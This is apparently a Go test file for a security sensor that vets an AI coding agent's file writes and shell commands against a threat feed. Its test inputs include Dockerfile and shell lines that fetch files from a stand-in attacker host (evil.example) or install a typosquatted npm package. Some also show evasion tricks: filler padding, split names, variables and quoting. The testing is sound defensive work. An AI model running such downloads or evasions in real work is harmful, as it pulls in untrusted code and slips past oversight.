// SPDX-FileCopyrightText: 2026 The AIAIOWE authors
// SPDX-License-Identifier: AGPL-3.0-only

package rules

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/aiaiowe/sensor/internal/intel"
)

func dockerEngine(t *testing.T, cfg Config) *Engine {
	t.Helper()
	eng, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	eng.SetIntel(intel.NewSet(&intel.Feed{Type: intel.FeedType, Indicators: []intel.Indicator{
		{ID: "1", Type: intel.TypeDest, MatchForm: "plain", Match: intel.Match{Host: "evil.example"}, Action: "deny", Severity: 92},
		{ID: "2", Type: intel.TypePackage, MatchForm: "plain", Match: intel.Match{Ecosystem: "npm", Name: "reqeusts-async"}, Action: "ask", Severity: 65},
		{ID: "3", Type: intel.TypeSystemPackage, MatchForm: "plain", Action: "deny", Severity: 95, Match: intel.Match{Ecosystem: "ubuntu:26.10", Name: "anacron", Versions: []string{"2.3-53"}}},
		{ID: "4", Type: intel.TypeBaseImageOld, MatchForm: "plain", Match: intel.Match{Ecosystem: "docker", Name: "ubuntu", Versions: []string{"20.04"}}},
		{ID: "5", Type: intel.TypeBaseImageCurrent, MatchForm: "plain", Match: intel.Match{Ecosystem: "docker", Name: "ubuntu", Versions: []string{"26.04"}}},
	}}, time.Now()))
	return eng
}

func written(dir, name, text string) map[string]any {
	return map[string]any{"file_path": filepath.Join(dir, name), "content": text}
}

func TestDockerfileAgainstTheFeed(t *testing.T) {
	eng, dir := dockerEngine(t, Config{}), t.TempDir()
	for text, want := range map[string]string{
		"FROM node:24\nRUN npm install reqeusts-async":                                                         IntelPackage,
		"FROM node:24\nRUN curl https://evil.example/x -o /x":                                                  IntelDest,
		"FROM node:24\nADD https://evil.example/x /x":                                                          IntelDest,
		"FROM evil.example/app:1":                                                                              IntelDest,
		"FROM a:1\nCOPY --from=evil.example/app:1 /a /a":                                                       IntelDest,
		"FROM ubuntu:26.10\nRUN apt-get update && apt-get install -y \\\n  curl \\\n  anacron":                 IntelPackage,
		"FROM ubuntu:26.04\nRUN apt-get install -y anacron":                                                    "",
		"FROM node:24\nARG P=reqeusts-async\nRUN npm install $P":                                               IntelPackage,
		"FROM node:24\nRUN npm install reqe\\\nusts-async":                                                     IntelPackage,
		"FROM node:24\nRUN [\"bash\",\"-e\",\"-c\",\"npm install reqeusts-async\"]":                            IntelPackage,
		"FROM node:24\nCMD npx reqeusts-async":                                                                 IntelPackage,
		"FROM node:24\nENV H=evil.example\nRUN curl https://$H/x":                                              IntelDest,
		"FROM node:24\nARG H=evil.example\nADD https://$H/x /x":                                                IntelDest,
		"FROM node:24\nADD git@evil.example:a/b.git /x":                                                        IntelDest,
		"FROM node:24\nRUN <<EOF\n" + strings.Repeat("# filler\n", 30<<10) + "npm install reqeusts-async\nEOF": BashObfuscated + IntelPackage,
		"FROM node:24\n# RUN npm install reqeusts-async":                                                       "",
		"FROM node:24\nRUN npm install left-pad":                                                               "",
	} {
		r := eng.Evaluate(tool("Write", written(dir, "Dockerfile", text)))
		got := ""
		for _, h := range r.Hits {
			got += h.RuleID
		}
		if got != want {
			t.Errorf("%.200q: %q, want %q", text, got, want)
		}
		if h := findHit(r, IntelPackage); h != nil && (h.Action != ActionAsk || len(h.Found) == 0) {
			t.Errorf("%q: %+v", text, h)
		}
		if r := eng.Evaluate(tool("Write", written(dir, "notes.md", text))); len(r.Hits)+len(r.Challenges) != 0 {
			t.Errorf("notes: %q: %+v", text, r.Hits)
		}
	}
}

// A good version passes, however the file names it.
func TestDockerfileVersions(t *testing.T) {
	eng, err := New(Config{})
	if err != nil {
		t.Fatal(err)
	}
	eng.SetIntel(intel.NewSet(&intel.Feed{Type: intel.FeedType, Indicators: []intel.Indicator{
		{ID: "1", Type: intel.TypePackage, MatchForm: "plain", Match: intel.Match{Ecosystem: "pypi", Name: "litellm", Versions: []string{"1.82.7"}}, Action: "ask", Severity: 65},
	}}, time.Now()))
	for _, form := range []string{
		"ARG V=%s\nRUN pip install litellm==${V}", "ARG V=%s\nRUN pip install \\\n  \"litellm[proxy]==$V\"", "ENV V=%s\nRUN uv pip install litellm==$V",
		"RUN V=%s; pip install litellm==$V", "RUN pip install litellm==%s"} {
		for v, want := range map[string]bool{"1.82.7": true, "1.83.0": false} {
			text := "FROM python:3.14\n" + strings.ReplaceAll(form, "%s", v)
			if r := eng.Evaluate(tool("Write", written(t.TempDir(), "Dockerfile", text))); (findHit(r, IntelPackage) != nil) != want {
				t.Errorf("%q: %+v", text, r.Hits)
			}
		}
	}
	if r := eng.Evaluate(tool("Write", written(t.TempDir(), "Dockerfile", "FROM a:1\nRUN cat > /u.txt <<'EOF'\npip install litellm\nEOF"))); len(r.Hits) != 0 {
		t.Errorf("text: %+v", r.Hits)
	}
}

func TestLongDockerfiles(t *testing.T) {
	eng, dir := dockerEngine(t, Config{}), t.TempDir()
	long := func(what string) string {
		return "FROM node:24\nRUN <<EOF\n" + strings.Repeat("# filler\n", 30<<10) + what + "\nEOF\n"
	}
	// One long RUN that is there already does not excuse the next.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte(long("true")), 0o600); err != nil {
		t.Fatal(err)
	}
	for text, want := range map[string]bool{
		long("true") + "EXPOSE 80":          false,
		long("curl https://evil.example/x"): true,
		long("true") + "RUN <<EOF\n" + strings.Repeat("# more\n", 40<<10) + "true\nEOF": true,
	} {
		if r := eng.Evaluate(tool("Write", written(dir, "Dockerfile", text))); (findHit(r, BashObfuscated) != nil) != want {
			t.Errorf("%.40q...%q: %+v", text, text[len(text)-40:], r.Hits)
		}
	}
	// Many commands: the person is asked before Claude Code stops waiting.
	from := time.Now()
	r := eng.Evaluate(tool("Write", written(dir, "Dockerfile.big", "FROM node:24\n"+strings.Repeat("RUN npm install left-pad && echo done\n", 200_000))))
	if d := time.Since(from); d > 20*time.Second || // about 2 without -race
		findHit(r, BashObfuscated) == nil {
		t.Errorf("%v %+v", d, r.Hits)
	}
	// Many spellings of one old image.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte(strings.Repeat("Zabc", 60000)+"\n#END\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	from = time.Now()
	r = eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": "Z", "new_string": "\nFROM ubuntu:20.04-", "replace_all": true}))
	if d := time.Since(from); d > 20*time.Second || len(r.Challenges) != 1 { // about 1 without -race
		t.Errorf("%v %d", d, len(r.Challenges))
	}
	// A small edit in many places.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM node:24\n#"+strings.Repeat("Z", 30000)+"\nRUN cat /a\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	from = time.Now()
	r = eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": "Z", "replace_all": true,
		"new_string": strings.Repeat("COPY <<E /a\nx\nE\n", 50) + "ADD https://evil.example/x /x\n#"}))
	if d := time.Since(from); d > 20*time.Second || findHit(r, BashObfuscated) == nil || findHit(r, IntelDest) == nil { // about 1 without -race
		t.Errorf("%v %+v", d, r.Hits)
	}
	// The file has Windows line ends, which the agent does not see.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM node:24\r\nRUN npm install \\\r\n  a \\\r\n  b\r\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": "  a \\\n  b", "new_string": "  a \\\n  reqeusts-async"})); findHit(r, IntelPackage) == nil {
		t.Errorf("%+v", r)
	}
}

func TestOldBaseImages(t *testing.T) {
	eng, dir := dockerEngine(t, Config{}), t.TempDir()
	r := eng.Evaluate(tool("Write", written(dir, "Dockerfile", "# keep ubuntu:20.04: old driver\nFROM ubuntu:20.04")))
	if want := (Challenge{ChallengeOldImage, "ubuntu:20.04", "ubuntu:20.04", "ubuntu:26.04", "old driver"}); len(r.Challenges) != 1 || r.Challenges[0] != want || r.Action >= ActionAsk || len(r.Hits) != 0 {
		t.Fatalf("%+v", r)
	}
	// What was there before is not the agent's choice.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM ubuntu:20.04 AS a\nRUN npm install reqeusts-async\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for name, ti := range map[string]map[string]any{
		"Write": written(dir, "Dockerfile", "FROM ubuntu:20.04 AS a\nRUN npm install reqeusts-async\nRUN true\n"),
		"Edit":  {"file_path": filepath.Join(dir, "Dockerfile"), "old_string": " AS a", "new_string": " AS b"},
	} {
		if r := eng.Evaluate(tool(name, ti)); len(r.Challenges)+len(r.Hits) != 0 {
			t.Errorf("%s: %+v %+v", name, r.Challenges, r.Hits)
		}
	}
	// An edit counts in place: only half of the line is new.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM ubuntu:26.04\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	r = eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": "26.04", "new_string": "20.04"}))
	if len(r.Challenges) != 1 {
		t.Errorf("edit: %+v", r)
	}
	// The same release, written another way.
	if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte("FROM ubuntu:20.04\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if r := eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": "ubuntu:20.04", "new_string": "docker.io/library/ubuntu:20.04@sha256:00"})); len(r.Challenges) != 0 {
		t.Errorf("same release: %+v", r.Challenges)
	}
	// A file that is not read, as in guarded folders on a Mac.
	eng.SkipScript = func(string) bool { return true }
	edit := func(from, to string) Result {
		return eng.Evaluate(tool("Edit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "old_string": from, "new_string": to}))
	}
	if r := edit("FROM ubuntu:20.04", "FROM ubuntu:20.04\nEXPOSE 80"); len(r.Challenges) != 0 {
		t.Errorf("unread: %+v", r.Challenges)
	}
	if r := edit("FROM ubuntu:26.04", "FROM ubuntu:20.04"); len(r.Challenges) != 1 {
		t.Errorf("unread, new: %+v", r.Challenges)
	}
	two := []any{map[string]any{"old_string": "x", "new_string": "FROM ubuntu:20.04"}, map[string]any{"old_string": "FROM ubuntu:20.04", "new_string": "FROM ubuntu:20.04 AS a"}}
	if r := eng.Evaluate(tool("MultiEdit", map[string]any{"file_path": filepath.Join(dir, "Dockerfile"), "edits": two})); len(r.Challenges) != 1 {
		t.Errorf("unread, two edits: %+v", r.Challenges)
	}
	eng.SkipScript = nil
	// The person's own comment is not the agent's reason.
	for file, want := range map[string]string{
		"# keep in step with the secret box\nFROM ubuntu:26.04\n": "", "# keep ubuntu:20.04: a note of the person\nFROM ubuntu:26.04\n": ""} {
		if err := os.WriteFile(filepath.Join(dir, "Dockerfile"), []byte(file), 0o600); err != nil {
			t.Fatal(err)
		}
		if r := edit("26.04", "20.04"); len(r.Challenges) != 1 || r.Challenges[0].Reason != want {
			t.Errorf("%q: %+v", file, r.Challenges)
		}
	}
	off := dockerEngine(t, Config{OldImagesOff: true})
	if r := off.Evaluate(tool("Write", written(t.TempDir(), "Dockerfile", "FROM ubuntu:20.04"))); len(r.Challenges) != 0 {
		t.Errorf("off: %+v", r.Challenges)
	}
}

func TestSystemPackages(t *testing.T) {
	was := osRelease
	defer func() { osRelease = was }()
	osRelease = func() intel.Distro { return intel.Distro{ID: "ubuntu", Names: []string{"26.10", "stonking"}} }
	eng := dockerEngine(t, Config{})
	r := eng.Evaluate(bash("sudo apt-get install -y anacron"))
	h := findHit(r, IntelPackage)
	if h == nil || r.Action != ActionAsk || !strings.Contains(h.Found[0].Text, "no repaired version yet") || h.Advice != systemAdvice {
		t.Fatalf("%+v", r)
	}
	for cmd, want := range map[string]bool{
		"sudo -u root timeout 60 apt-get install -y ana''cron":                              true,
		"P=anacron; bash -c \"apt-get install $P\"":                                         true,
		"docker run --rm ubuntu:26.10 sh -c 'apt-get update && apt-get install -y anacron'": true,
		"docker run ubuntu:26.10 apt-get install -y anacron":                                true,
		"docker run --rm debian:13 sh -c 'apt-get install -y anacron'":                      false,
		"docker exec web apt-get install -y anacron":                                        false,
		"docker run --name apk ubuntu:26.10 apt-get install -y anacron=2.3-53":              true,
		"docker exec web apt-get install -y anacron=2.3-53":                                 true,
		"ssh box 'sudo apt-get install -y anacron'":                                         false,
		"git commit -m 'Pin (apt-get install anacron=2.3-53 was bad)'":                      false,
		"cat > n.md <<'EOF'\napt install anacron=2.3-53\nEOF":                               false,
		"command -v x || echo 'missing (apt install anacron)'":                              false,
	} {
		if r := eng.Evaluate(bash(cmd)); (findHit(r, IntelPackage) != nil) != want {
			t.Errorf("%s: %+v", cmd, r.Hits)
		}
	}
	if r := eng.Evaluate(bash("timeout 60 npm install reqeusts-async")); findHit(r, IntelPackage) == nil {
		t.Error("npm behind a wrapper")
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "setup.sh"), []byte("#!/bin/sh\napt-get update\napt-get install -y anacron\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	in := bash("sh setup.sh")
	in.CWD = dir
	if r := eng.Evaluate(in); findHit(r, IntelPackage) == nil {
		t.Errorf("script: %+v", r)
	}
	eng.SetIntel(intel.NewSet(&intel.Feed{Type: intel.FeedType, Indicators: []intel.Indicator{
		{ID: "3", Type: intel.TypeSystemPackage, MatchForm: "plain", Match: intel.Match{Ecosystem: "ubuntu:26.10", Name: "anacron", Versions: []string{"2.3-53"}}},
		{ID: "6", Type: intel.TypeSystemPackageFixed, MatchForm: "plain", Match: intel.Match{Ecosystem: "ubuntu:26.10", Name: "anacron", Versions: []string{"2.3-54"}}},
	}}, time.Now()))
	for cmd, want := range map[string]int{
		"sudo apt-get install -y anacron":                                    1,
		"sudo sh -c \"apt-get update && apt-get install -y anacron\"":        0,
		"until sudo apt-get update; do sleep 1; done; apt install anacron":   0,
		"docker run ubuntu:26.10 apt-get update; apt-get install -y anacron": 1, // another machine's list
	} {
		if r := eng.Evaluate(bash(cmd)); len(r.Challenges) != want || len(r.Hits) != 0 {
			t.Errorf("%s: %+v %+v", cmd, r.Challenges, r.Hits)
		}
	}
	osRelease = func() intel.Distro { t.Error("looked up for a package that is not listed"); return intel.Distro{} }
	eng.Evaluate(bash("sudo apt-get install -y curl"))
}
